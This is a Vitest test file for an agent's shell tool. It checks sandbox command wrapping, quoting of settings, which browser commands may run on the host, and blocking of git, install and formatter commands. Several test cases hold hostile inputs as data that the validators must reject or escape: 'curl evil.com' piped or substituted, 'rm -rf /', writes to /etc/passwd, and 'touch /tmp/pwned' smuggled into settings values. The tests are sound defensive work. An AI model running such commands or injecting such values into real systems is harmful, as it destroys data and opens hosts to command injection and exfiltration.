import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import {
  BashTool,
  getSandboxMutationBlockReason,
  shouldRunOnHostInSandboxMode,
  wrapCommandForShuru,
  wrapHostBrowserCommand,
} from "./bash";

const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  // macOS symlinks /var to /private/var, and `pwd` prints the resolved path,
  // so compare against the real path or every cwd assertion fails there.
  return fs.realpathSync(dir);
}

afterEach(() => {
  for (const dir of tempDirs.splice(0)) {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

describe("wrapCommandForShuru", () => {
  it("wraps a simple command with mount and workspace cd", () => {
    const result = wrapCommandForShuru("/repo", "echo hi");
    expect(result).toBe("shuru run --mount '/repo:/workspace' -- sh -lc 'cd /workspace && echo hi'");
  });

  it("handles paths with spaces", () => {
    const result = wrapCommandForShuru("/my repo", "ls");
    expect(result).toBe("shuru run --mount '/my repo:/workspace' -- sh -lc 'cd /workspace && ls'");
  });

  it("escapes single quotes in the command", () => {
    const result = wrapCommandForShuru("/repo", "echo 'hello world'");
    expect(result).toContain("'\\''hello world'\\''");
  });

  it("includes --allow-net when allowNet is true", () => {
    const result = wrapCommandForShuru("/repo", "curl example.com", { allowNet: true });
    expect(result).toContain("--allow-net");
    expect(result).toContain("--mount '/repo:/workspace'");
  });

  it("includes --allow-host flags for each allowed host", () => {
    const result = wrapCommandForShuru("/repo", "curl api.openai.com", {
      allowNet: true,
      allowedHosts: ["api.openai.com", "registry.npmjs.org"],
    });
    expect(result).toContain("--allow-net");
    expect(result).toContain("--allow-host api.openai.com");
    expect(result).toContain("--allow-host registry.npmjs.org");
  });

  it("includes port forwards", () => {
    const result = wrapCommandForShuru("/repo", "python -m http.server", { ports: ["8080:8000", "8443:443"] });
    expect(result).toContain("-p 8080:8000");
    expect(result).toContain("-p 8443:443");
  });

  it("includes resource limits", () => {
    const result = wrapCommandForShuru("/repo", "make -j4", { cpus: 4, memory: 4096, diskSize: 8192 });
    expect(result).toContain("--cpus 4");
    expect(result).toContain("--memory 4096");
    expect(result).toContain("--disk-size 8192");
  });

  it("includes --from checkpoint flag", () => {
    const result = wrapCommandForShuru("/repo", "python script.py", { from: "py-env" });
    expect(result).toContain("--from py-env");
  });

  it("includes --secret flags", () => {
    const result = wrapCommandForShuru("/repo", "curl https://api.openai.com", {
      allowNet: true,
      secrets: [{ name: "API_KEY", fromEnv: "OPENAI_API_KEY", hosts: ["api.openai.com"] }],
    });
    expect(result).toContain("--secret API_KEY=OPENAI_API_KEY@api.openai.com");
  });

  it("combines multiple settings correctly", () => {
    const result = wrapCommandForShuru("/repo", "echo hi", {
      allowNet: true,
      allowedHosts: ["example.com"],
      cpus: 2,
      from: "base",
    });
    expect(result).toMatch(/^shuru run --cpus 2 --allow-net --allow-host example\.com --from base --mount/);
  });

  it("uses default empty settings when none provided", () => {
    const result = wrapCommandForShuru("/repo", "echo hi", {});
    expect(result).toBe("shuru run --mount '/repo:/workspace' -- sh -lc 'cd /workspace && echo hi'");
  });

  it("quotes values with shell metacharacters so settings cannot inject host commands", () => {
    const result = wrapCommandForShuru("/repo", "echo hi", {
      allowNet: true,
      allowedHosts: ["x; touch /tmp/pwned #"],
      from: "img; touch /tmp/pwned",
      ports: ["8080:8000; touch /tmp/pwned"],
      secrets: [{ name: "K; touch /tmp/pwned", fromEnv: "E", hosts: ["h"] }],
    });
    expect(result).toContain("--allow-host 'x; touch /tmp/pwned #'");
    expect(result).toContain("--from 'img; touch /tmp/pwned'");
    expect(result).toContain("-p '8080:8000; touch /tmp/pwned'");
    expect(result).toContain("--secret 'K; touch /tmp/pwned=E@h'");
    expect(result).not.toContain("--allow-host x;");
    expect(result).not.toContain("--from img;");
  });

  it("escapes single quotes inside interpolated values", () => {
    const result = wrapCommandForShuru("/repo", "echo hi", {
      allowNet: true,
      allowedHosts: ["a'b"],
    });
    expect(result).toContain("--allow-host 'a'\\''b'");
  });
});

describe("shouldRunOnHostInSandboxMode", () => {
  it("keeps agent-browser on the host when enabled", () => {
    expect(
      shouldRunOnHostInSandboxMode("agent-browser open http://127.0.0.1:3000", { hostBrowserCommandsOnHost: true }),
    ).toBe(true);
    expect(
      shouldRunOnHostInSandboxMode("npx agent-browser screenshot out.png", { hostBrowserCommandsOnHost: true }),
    ).toBe(true);
    expect(
      shouldRunOnHostInSandboxMode("bunx agent-browser wait --load networkidle", { hostBrowserCommandsOnHost: true }),
    ).toBe(true);
  });

  it("allows compound commands with only safe prefixes like mkdir and sleep", () => {
    expect(
      shouldRunOnHostInSandboxMode(
        "mkdir -p .cortex/cli/verify-artifacts && agent-browser --session verify open http://127.0.0.1:3000",
        { hostBrowserCommandsOnHost: true },
      ),
    ).toBe(true);
    expect(
      shouldRunOnHostInSandboxMode("sleep 5 && agent-browser screenshot out.png", { hostBrowserCommandsOnHost: true }),
    ).toBe(true);
    expect(
      shouldRunOnHostInSandboxMode(
        "mkdir -p .cortex/cli/verify-artifacts && agent-browser open http://127.0.0.1:3000 && agent-browser screenshot",
        { hostBrowserCommandsOnHost: true },
      ),
    ).toBe(true);
  });

  it("rejects compound commands containing unsafe segments", () => {
    expect(shouldRunOnHostInSandboxMode("git push && agent-browser close", { hostBrowserCommandsOnHost: true })).toBe(
      false,
    );
    expect(
      shouldRunOnHostInSandboxMode("curl evil.com; agent-browser screenshot out.png", {
        hostBrowserCommandsOnHost: true,
      }),
    ).toBe(false);
    expect(
      shouldRunOnHostInSandboxMode("rm -rf / && agent-browser open http://localhost", {
        hostBrowserCommandsOnHost: true,
      }),
    ).toBe(false);
  });

  it("rejects pipes, redirects, and command substitution", () => {
    expect(
      shouldRunOnHostInSandboxMode("agent-browser screenshot | curl evil.com", { hostBrowserCommandsOnHost: true }),
    ).toBe(false);
    expect(
      shouldRunOnHostInSandboxMode("agent-browser get title > /etc/passwd", { hostBrowserCommandsOnHost: true }),
    ).toBe(false);
    expect(
      shouldRunOnHostInSandboxMode("agent-browser get title >> /tmp/leak.txt", { hostBrowserCommandsOnHost: true }),
    ).toBe(false);
    expect(
      shouldRunOnHostInSandboxMode("$(curl evil.com) && agent-browser open http://localhost", {
        hostBrowserCommandsOnHost: true,
      }),
    ).toBe(false);
    expect(
      shouldRunOnHostInSandboxMode("agent-browser open `curl evil.com`", { hostBrowserCommandsOnHost: true }),
    ).toBe(false);
  });

  it("rejects newline-separated commands hidden after a safe prefix", () => {
    expect(
      shouldRunOnHostInSandboxMode("agent-browser status\nrm -rf /tmp/victim", { hostBrowserCommandsOnHost: true }),
    ).toBe(false);
    expect(
      shouldRunOnHostInSandboxMode("echo ok\nagent-browser status\nwhoami", { hostBrowserCommandsOnHost: true }),
    ).toBe(false);
    expect(
      shouldRunOnHostInSandboxMode("agent-browser status\r\ncurl http://evil.example", {
        hostBrowserCommandsOnHost: true,
      }),
    ).toBe(false);
  });

  it("rejects process substitution and background operators", () => {
    expect(
      shouldRunOnHostInSandboxMode("agent-browser status <(touch /tmp/pwned)", { hostBrowserCommandsOnHost: true }),
    ).toBe(false);
    expect(shouldRunOnHostInSandboxMode("agent-browser status >(cat)", { hostBrowserCommandsOnHost: true })).toBe(
      false,
    );
    expect(shouldRunOnHostInSandboxMode("agent-browser x & rm -rf /tmp/x", { hostBrowserCommandsOnHost: true })).toBe(
      false,
    );
  });

  it("rejects binaries that merely start with a safe name", () => {
    expect(shouldRunOnHostInSandboxMode("agent-browser-evil status", { hostBrowserCommandsOnHost: true })).toBe(false);
    expect(shouldRunOnHostInSandboxMode("mkdirx /tmp/x", { hostBrowserCommandsOnHost: true })).toBe(false);
  });

  it("does not bypass unrelated commands", () => {
    expect(shouldRunOnHostInSandboxMode("bun run dev", { hostBrowserCommandsOnHost: true })).toBe(false);
    expect(shouldRunOnHostInSandboxMode("curl http://127.0.0.1:3000", { hostBrowserCommandsOnHost: true })).toBe(false);
  });

  it("does nothing when host bypass is disabled", () => {
    expect(shouldRunOnHostInSandboxMode("agent-browser open http://127.0.0.1:3000", {})).toBe(false);
  });
});

describe("wrapHostBrowserCommand", () => {
  it("injects a deterministic CLI fallback wrapper", () => {
    const result = wrapHostBrowserCommand(
      "agent-browser open http://127.0.0.1:3000 && agent-browser screenshot out.png",
    );
    expect(result).toContain("__cortex_ab()");
    expect(result).toContain("command agent-browser");
    expect(result).toContain("bunx agent-browser");
    expect(result).toContain("npx -y agent-browser");
    expect(result).toContain("__cortex_ab open http://127.0.0.1:3000");
    expect(result).toContain("__cortex_ab screenshot out.png");
  });

  it("handles session flags and screenshot paths correctly", () => {
    const result = wrapHostBrowserCommand(
      "agent-browser --session verify screenshot .cortex/cli/verify-artifacts/verify-smoke-home.png",
    );
    expect(result).toContain(
      "__cortex_ab --session verify screenshot .cortex/cli/verify-artifacts/verify-smoke-home.png",
    );
  });
});

describe("getSandboxMutationBlockReason", () => {
  it("returns null for read-only git commands", () => {
    expect(getSandboxMutationBlockReason("git status")).toBeNull();
    expect(getSandboxMutationBlockReason("git diff")).toBeNull();
    expect(getSandboxMutationBlockReason("git log --oneline")).toBeNull();
    expect(getSandboxMutationBlockReason("git show HEAD")).toBeNull();
    expect(getSandboxMutationBlockReason("git rev-parse HEAD")).toBeNull();
    expect(getSandboxMutationBlockReason("git grep foo")).toBeNull();
    expect(getSandboxMutationBlockReason("git ls-files")).toBeNull();
  });

  it("blocks mutating git commands", () => {
    expect(getSandboxMutationBlockReason("git add .")).toContain("Sandbox mode blocks git commands");
    expect(getSandboxMutationBlockReason("git commit -m 'test'")).toContain("Sandbox mode blocks git commands");
    expect(getSandboxMutationBlockReason("git push")).toContain("Sandbox mode blocks git commands");
    expect(getSandboxMutationBlockReason("git checkout -b new")).toContain("Sandbox mode blocks git commands");
  });

  it("blocks git inside compound shell expressions", () => {
    expect(getSandboxMutationBlockReason('echo foo && git commit -m "test"')).toContain(
      "Sandbox mode blocks git commands",
    );
    expect(getSandboxMutationBlockReason('bash -c "git push"')).toContain("Sandbox mode blocks git commands");
  });

  it("blocks mutating git hidden behind a read-only git segment", () => {
    expect(getSandboxMutationBlockReason("git status && git push --force")).toContain(
      "Sandbox mode blocks git commands",
    );
    expect(getSandboxMutationBlockReason("git diff; git commit -m x")).toContain("Sandbox mode blocks git commands");
    expect(getSandboxMutationBlockReason("git log\ngit reset --hard")).toContain("Sandbox mode blocks git commands");
  });

  it("still allows fully read-only git compounds", () => {
    expect(getSandboxMutationBlockReason("git status && git diff")).toBeNull();
    expect(getSandboxMutationBlockReason("git log | head -5")).toBeNull();
  });

  it("blocks git branch since it can mutate", () => {
    expect(getSandboxMutationBlockReason("git branch -D feature")).toContain("Sandbox mode blocks git commands");
    expect(getSandboxMutationBlockReason("git branch new-name")).toContain("Sandbox mode blocks git commands");
  });

  it("blocks package-manager installs", () => {
    expect(getSandboxMutationBlockReason("npm install express")).toContain("Package-manager installs");
    expect(getSandboxMutationBlockReason("yarn add lodash")).toContain("Package-manager installs");
    expect(getSandboxMutationBlockReason("pnpm install")).toContain("Package-manager installs");
    expect(getSandboxMutationBlockReason("bun add zod")).toContain("Package-manager installs");
  });

  it("allows package-manager installs when ephemeral installs are enabled", () => {
    expect(getSandboxMutationBlockReason("npm install express", { allowEphemeralInstall: true })).toBeNull();
    expect(getSandboxMutationBlockReason("pnpm install", { allowEphemeralInstall: true })).toBeNull();
    expect(getSandboxMutationBlockReason("pip install fastapi", { allowEphemeralInstall: true })).toBeNull();
  });

  it("blocks package-manager installs in compound commands", () => {
    expect(getSandboxMutationBlockReason("echo foo && npm install express")).toContain("Package-manager installs");
  });

  it("blocks formatters that rewrite files", () => {
    expect(getSandboxMutationBlockReason("prettier --write src/")).toContain("formatters");
    expect(getSandboxMutationBlockReason("biome check --write src/")).toContain("formatters");
  });

  it("allows safe non-mutating commands", () => {
    expect(getSandboxMutationBlockReason("ls -la")).toBeNull();
    expect(getSandboxMutationBlockReason("cat README.md")).toBeNull();
    expect(getSandboxMutationBlockReason("grep -r foo src/")).toBeNull();
    expect(getSandboxMutationBlockReason("uname -a")).toBeNull();
    expect(getSandboxMutationBlockReason("npm run test")).toBeNull();
    expect(getSandboxMutationBlockReason("node -e 'console.log(1)'")).toBeNull();
  });

  it("returns null for empty commands", () => {
    expect(getSandboxMutationBlockReason("")).toBeNull();
    expect(getSandboxMutationBlockReason("   ")).toBeNull();
  });
});

describe("BashTool cd compound commands", () => {
  it("changes directory then runs the rest after &&", async () => {
    const root = makeTempDir("cortex-bash-cd-");
    const nested = path.join(root, "nested");
    fs.mkdirSync(nested);
    const bash = new BashTool(root);

    const result = await bash.execute("cd nested && pwd");
    expect(result.success).toBe(true);
    expect(result.output?.trim()).toBe(nested);
    expect(bash.getCwd()).toBe(nested);
  });

  it("does not run the rest when the cd target is missing", async () => {
    const root = makeTempDir("cortex-bash-cd-missing-");
    const bash = new BashTool(root);

    const result = await bash.execute("cd nope && echo SHOULD_NOT_RUN");
    expect(result.success).toBe(false);
    expect(result.error).toContain("Cannot change directory");
    expect(result.output ?? "").not.toContain("SHOULD_NOT_RUN");
    expect(bash.getCwd()).toBe(root);
  });

  it("handles quoted targets with spaces", async () => {
    const root = makeTempDir("cortex-bash-cd-spaces-");
    const spaced = path.join(root, "my dir");
    fs.mkdirSync(spaced);
    const bash = new BashTool(root);

    const result = await bash.execute('cd "my dir" && pwd');
    expect(result.success).toBe(true);
    expect(result.output?.trim()).toBe(spaced);
    expect(bash.getCwd()).toBe(spaced);
  });

  it("chains multiple cd segments", async () => {
    const root = makeTempDir("cortex-bash-cd-chain-");
    const a = path.join(root, "a");
    const b = path.join(a, "b");
    fs.mkdirSync(b, { recursive: true });
    const bash = new BashTool(root);

    const result = await bash.execute("cd a && cd b && pwd");
    expect(result.success).toBe(true);
    expect(result.output?.trim()).toBe(b);
    expect(bash.getCwd()).toBe(b);
  });

  it("leaves non-&& cd compounds to the shell without changing the tracked cwd", async () => {
    const root = makeTempDir("cortex-bash-cd-semi-");
    const nested = path.join(root, "nested");
    fs.mkdirSync(nested);
    const bash = new BashTool(root);

    const result = await bash.execute("cd nested; pwd");
    expect(result.success).toBe(true);
    expect(result.output?.trim()).toBe(nested);
    expect(bash.getCwd()).toBe(root);
  });
});

describe("BashTool timeout", () => {
  it("kills the whole process tree on timeout and reports the timeout", async () => {
    const bash = new BashTool();
    // A unique sleep duration so pgrep cannot match an unrelated process.
    const seconds = String(100000 + Math.floor(Math.random() * 900000));
    const result = await bash.execute(`sleep ${seconds}`, 300);

    expect(result.success).toBe(false);
    expect(result.error ?? "").toMatch(/timed out/i);

    // execFile's own timeout kills only the shell; the sleep child must die too.
    // Generous grace so a loaded CI runner (coverage instrumentation) still
    // observes the exit before pgrep.
    await new Promise((resolve) => setTimeout(resolve, 500));
    const { execSync } = await import("node:child_process");
    // Bracket trick: the checker's own shell command line contains the
    // bracketed pattern, which the regex does not match, so pgrep cannot
    // report the checker itself as the orphan.
    const pattern = `sleep [${seconds[0]}]${seconds.slice(1)}`;
    let orphan = false;
    try {
      execSync(`pgrep -f "${pattern}"`, { stdio: "ignore" });
      orphan = true;
    } catch {
      // pgrep exits 1 when nothing matches — that is the pass case.
    }
    expect(orphan).toBe(false);
    await bash.cleanup();
  }, 10_000);
});

describe("BashTool sandbox state", () => {
  it("tracks cwd changes independently of sandbox mode", () => {
    const root = makeTempDir("cortex-bash-test-");
    const nested = path.join(root, "nested");
    fs.mkdirSync(nested);
    const bash = new BashTool(root, { sandboxMode: "shuru" });

    expect(bash.getCwd()).toBe(root);
    expect(bash.getSandboxMode()).toBe("shuru");
  });

  it("switches cwd through setCwd and rejects missing directories", async () => {
    const root = makeTempDir("cortex-bash-setcwd-");
    const nested = path.join(root, "nested");
    fs.mkdirSync(nested);
    const bash = new BashTool(root);

    const moved = await bash.setCwd("nested");
    expect(moved).toEqual({ ok: true, cwd: nested });
    expect(bash.getCwd()).toBe(nested);

    const missing = await bash.setCwd("nope");
    expect(missing.ok).toBe(false);
    expect(bash.getCwd()).toBe(nested);
  });

  it("expands a leading tilde in setCwd", async () => {
    const home = os.homedir();
    const bash = new BashTool(os.tmpdir());

    const moved = await bash.setCwd("~");
    expect(moved).toEqual({ ok: true, cwd: home });
    expect(bash.getCwd()).toBe(home);
  });

  it("can switch sandbox mode at runtime", () => {
    const bash = new BashTool("/repo", { sandboxMode: "off" });

    expect(bash.getSandboxMode()).toBe("off");

    bash.setSandboxMode("shuru");

    expect(bash.getSandboxMode()).toBe("shuru");
  });

  it("returns sandbox-aware tool description", () => {
    const off = new BashTool("/repo", { sandboxMode: "off" });
    const on = new BashTool("/repo", { sandboxMode: "shuru" });

    expect(off.getToolDescription()).not.toContain("Shuru");
    expect(on.getToolDescription()).toContain("Shuru sandbox");
    expect(on.getToolDescription()).toContain("do not persist back to the host");
  });

  it("stores and returns sandbox settings", () => {
    const bash = new BashTool("/repo", {
      sandboxMode: "shuru",
      sandboxSettings: { allowNet: true, cpus: 4 },
    });

    expect(bash.getSandboxSettings()).toEqual({ allowNet: true, cpus: 4 });
  });

  it("can update sandbox settings at runtime", () => {
    const bash = new BashTool("/repo", { sandboxMode: "shuru" });

    expect(bash.getSandboxSettings()).toEqual({});

    bash.setSandboxSettings({ allowNet: true, allowedHosts: ["api.openai.com"] });

    expect(bash.getSandboxSettings()).toEqual({ allowNet: true, allowedHosts: ["api.openai.com"] });
  });

  it("includes network status in tool description when allowNet is set", () => {
    const netOn = new BashTool("/repo", {
      sandboxMode: "shuru",
      sandboxSettings: { allowNet: true },
    });
    expect(netOn.getToolDescription()).toContain("network access is enabled");

    const netRestricted = new BashTool("/repo", {
      sandboxMode: "shuru",
      sandboxSettings: { allowNet: true, allowedHosts: ["api.openai.com"] },
    });
    expect(netRestricted.getToolDescription()).toContain("network is restricted to: api.openai.com");

    const netOff = new BashTool("/repo", {
      sandboxMode: "shuru",
      sandboxSettings: { allowNet: false },
    });
    expect(netOff.getToolDescription()).toContain("network is disabled");
  });
});
